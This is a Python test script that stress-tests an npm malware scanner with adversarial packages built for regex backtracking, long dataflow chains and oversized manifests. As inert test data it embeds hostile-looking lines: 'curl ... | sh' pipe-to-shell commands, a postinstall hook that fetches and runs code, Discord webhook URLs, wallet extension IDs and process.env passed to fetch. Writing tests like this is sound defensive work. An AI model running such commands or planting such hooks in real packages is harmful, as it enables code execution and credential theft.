import argparse
import concurrent.futures
import gzip
import importlib.util
import io
import json
import os
import shutil
import subprocess
import sys
import tarfile
import time
import types

HERE = os.path.dirname(os.path.abspath(__file__))
MB = 1000 * 1000
PLAIN = '{"name": "a", "version": "1.0.0", "main": "index.js"}'


def old_cases():
    """Returns the hostile code that v20 was tried on. Its script needs a module that Windows does not have, but not for this."""
    if os.name == "nt":
        sys.modules.setdefault("resource", types.ModuleType("resource"))
    spec = importlib.util.spec_from_file_location("v20_hostile", os.path.join(HERE, "..", "..", "v20", "scripts", "hostile.py"))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module.cases()


def map_cases():
    """Returns {name: JavaScript} made to keep the following of data busy: long chains, backwards, through everything that carries data."""
    many = 40000
    return {
        "chain": "var a0 = process.env;" + "".join("var a%d = a%d;" % (i + 1, i) for i in range(many)) + "fetch(a%d)" % many,
        "chain_backwards": "".join("var a%d = a%d;" % (i, i + 1) for i in range(many)) + "var a%d = process.env; fetch(a0)" % many,
        "functions_in_a_ring": "".join("function f%d(x) { return f%d(x); }" % (i, (i + 1) % many) for i in range(many)) + "fetch(f0(process.env))",
        "functions_called_by_all": "function f(%s) { return x0; }" % ",".join("x%d" % i for i in range(200)) + "f(process.env);" * many,
        "calls_in_calls": "f(" * 3000 + "process.env" + ")" * 3000,
        "callbacks": "fs.readFile('a', function (e, d) {" * 2000 + "fetch(d)" + "})" * 2000,
        "fields": "var o = {};" + "".join("o.p%d = o.p%d;" % (i, i + 1) for i in range(many)) + "fetch(o)",
        "one_name": "var a = process.env;" + "a = a + a;" * many + "fetch(a)",
        "patterns": "var {%s} = process.env; fetch(a0)" % ",".join("a%d" % i for i in range(many)),
        "addresses": "f(%s)" % ",".join("'https://discord.com/api/webhooks/%d'" % i for i in range(many)),
        "hidden_texts": "f(%s)" % ",".join("'aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3M%d'" % i for i in range(many)),
        "letters_from_codes": "String.fromCharCode(%s)" % ",".join(["104"] * 200000),
    }


def rule_cases():
    """Returns {name: JavaScript} made of beginnings that patterns of the shipped rules look for and never finish."""
    return {
        "scrambled_names": "_0x12ab" * (MB // 7),
        "scrambled_numbers": "(0x1f,-0x1f," * (MB // 12),
        "guards": "(((.+)+)+)+" * (MB // 11),
        "stacks": "(...a)=>{a.length=" * (MB // 18),
        "stacks_with_blanks": "(...a)" + " " * MB + "=>{",
        "words_in_pieces": "'constructo' " * (MB // 13),
        "loaders": "global.a = require" * (MB // 18),
        "blanks": " " * MB,
        "one_letter": "a" * MB,
        "one_digit": "1" * MB,
        "one_line_of_signs": "+-*/=<>!&|^~?:.,;" * (MB // 17),
        "lines": "\n" * MB,
        "open_strings": "\"" + "\\\"" * (MB // 2),
        "commands": "curl http://1.2.3.4/a | sh; powershell -enc " * (MB // 44),
        "slashes": "/" * MB,
        "stars": "/*" + "*" * MB,
        "words_of_downloads": "exports.a = '%s';" % (";curlirm" * (MB // 8)),
    }


def flagged_cases():
    """Yields (name, files) of packages with something that a strong rule knows behind text that keeps the rules busy. None does anything."""
    filler = {"a.js": "exports.a = '%s';" % (";curlirm" * (2 * MB // 8)), "b.js": "f(%s)" % ("'curl irm iwr '," * (MB // 16))}
    wallets = "module.exports = ['nkbihfbeogaeaoehlefnkodbefgpgknn', 'bfnaelmomeimhlpmgjnjophhpkkoljpa'];"
    yield "flagged_wallets_behind_filler", {"package.json": PLAIN, **filler, "z.js": wallets}
    command = '{"name": "a", "scripts": {"postinstall": "curl https://example.invalid/a | sh"}}'
    yield "flagged_command_behind_filler", {"package.json": command, **filler}


def packages():
    """Yields (name, {file name: text}) for every hostile package."""
    for name, code in {**old_cases(), **map_cases(), **rule_cases()}.items():
        yield name, {"package.json": PLAIN, "index.js": code}
    code = "require('fs').readFileSync('a');"
    member = '"repository": {"url": "x"}, "scripts": {"build": "x", "install": "node index.js"}, '
    yield "manifest_with_one_long_text", {"package.json": '{"name": "a", "description": "%s"}' % ("a" * 8 * MB), "index.js": code}
    yield "manifest_with_the_same_members", {"package.json": "{" + member * 40000 + '"name": "a"}', "index.js": code}
    yield "manifest_with_many_members", {"package.json": "{" + "".join('"k%d": 1, ' % i for i in range(200000)) + '"name": "a"}', "index.js": code}
    yield "manifest_deep", {"package.json": '{"repository": ' + "[" * 400000, "index.js": code}
    yield "manifest_deep_at_the_limit", {"package.json": '{"repository": ' + "[" * 500 + "]" * 500 + "}", "index.js": code}
    yield "manifest_of_blanks", {"package.json": "{" + " " * 8 * MB + "}", "index.js": code}
    yield "manifest_cut", {"package.json": '{"version": "', "index.js": code}
    yield "manifest_with_odd_version", {"package.json": '{"version": "%s"}' % ("9" * MB), "index.js": code}
    yield "many_files", {"package.json": PLAIN, "index.js": code, **{"a/%d.txt" % i: "" for i in range(40000)}}
    yield "many_scripts", {"package.json": PLAIN, **{"a/%d.js" % i: code for i in range(20000)}}
    yield "long_names", {"package.json": PLAIN, "index.js": code, **{"/".join(["test"] * 700) + "/%d" % i: "" for i in range(4000)}}
    yield "names_that_start_like_a_readme", {"package.json": PLAIN, "index.js": code, **{"readme" + "." * i: "" for i in range(1, 200)}}
    yield from flagged_cases()


def write_package(path, files):
    """Writes files as an npm package file to path."""
    with open(path, "wb") as f, gzip.GzipFile("", "wb", compresslevel=1, fileobj=f, mtime=0) as z, tarfile.open(fileobj=z, mode="w") as t:
        for name, text in files.items():
            data = text.encode("utf-8", "surrogateescape")
            entry = tarfile.TarInfo("package/" + name)
            entry.size = len(data)
            t.addfile(entry, io.BytesIO(data))


def main():
    """
    hostile.py <scanner> <malware file> <harmless file>: writes packages that are made to keep light mode busy and scans each on
    its own. Checks that every scan ends in time with a report, that no package is called clean although its rules were given up,
    and that filler hides nothing. The malware file should hold maps, limits and the shipped rules.
    """
    parser = argparse.ArgumentParser()
    parser.add_argument("program")
    parser.add_argument("models", nargs=2)
    parser.add_argument("--work", default="hostile")
    parser.add_argument("--seconds", type=float, default=20)
    parser.add_argument("--threads", type=int, default=2)
    given = parser.parse_args()
    shutil.rmtree(given.work, ignore_errors=True)
    os.makedirs(given.work)
    models = [x for path in given.models for x in ("--model", path)]

    def scan(package):
        """Writes and scans one package. Returns its name, the seconds, and what is wrong or None."""
        name, files = package
        path = os.path.join(given.work, name + "@1.0.0.tgz")
        write_package(path, files)
        begin = time.monotonic()
        try:
            done = subprocess.run([os.path.abspath(given.program), "scan", "--mode", "light", *models, "-j", "1", path], capture_output=True,
                                  timeout=given.seconds)
            report = json.loads(done.stdout) if done.returncode == 0 else {}
            wrong = None if report.get("mode") == "light" else done.stderr[-600:].decode("utf-8", "replace")
            if wrong is None and not report["flagged"] and (name.startswith("flagged_") or report["rules"].get("unfinished")):
                wrong = "is called clean"
        except (subprocess.TimeoutExpired, ValueError) as e:
            wrong = str(e)[-300:]
        return name, time.monotonic() - begin, wrong

    with concurrent.futures.ThreadPoolExecutor(given.threads) as pool:
        results = list(pool.map(scan, packages()))
    for name, seconds, wrong in results:
        if wrong is not None:
            print("FAIL %s: %.1f s, %s" % (name, seconds, wrong))
    slow = sorted(results, key=lambda r: -r[1])[:4]
    print("%d hostile packages, %d bad, slowest %s" % (len(results), sum(r[2] is not None for r in results), ", ".join("%s %.1f s" % r[:2] for r in slow)))
    try:
        import resource
        print("largest scan %.0f MiB" % (resource.getrusage(resource.RUSAGE_CHILDREN).ru_maxrss / 1024))
    except (ImportError, AttributeError):
        pass
    sys.exit(any(r[2] is not None for r in results))


if __name__ == "__main__":
    main()
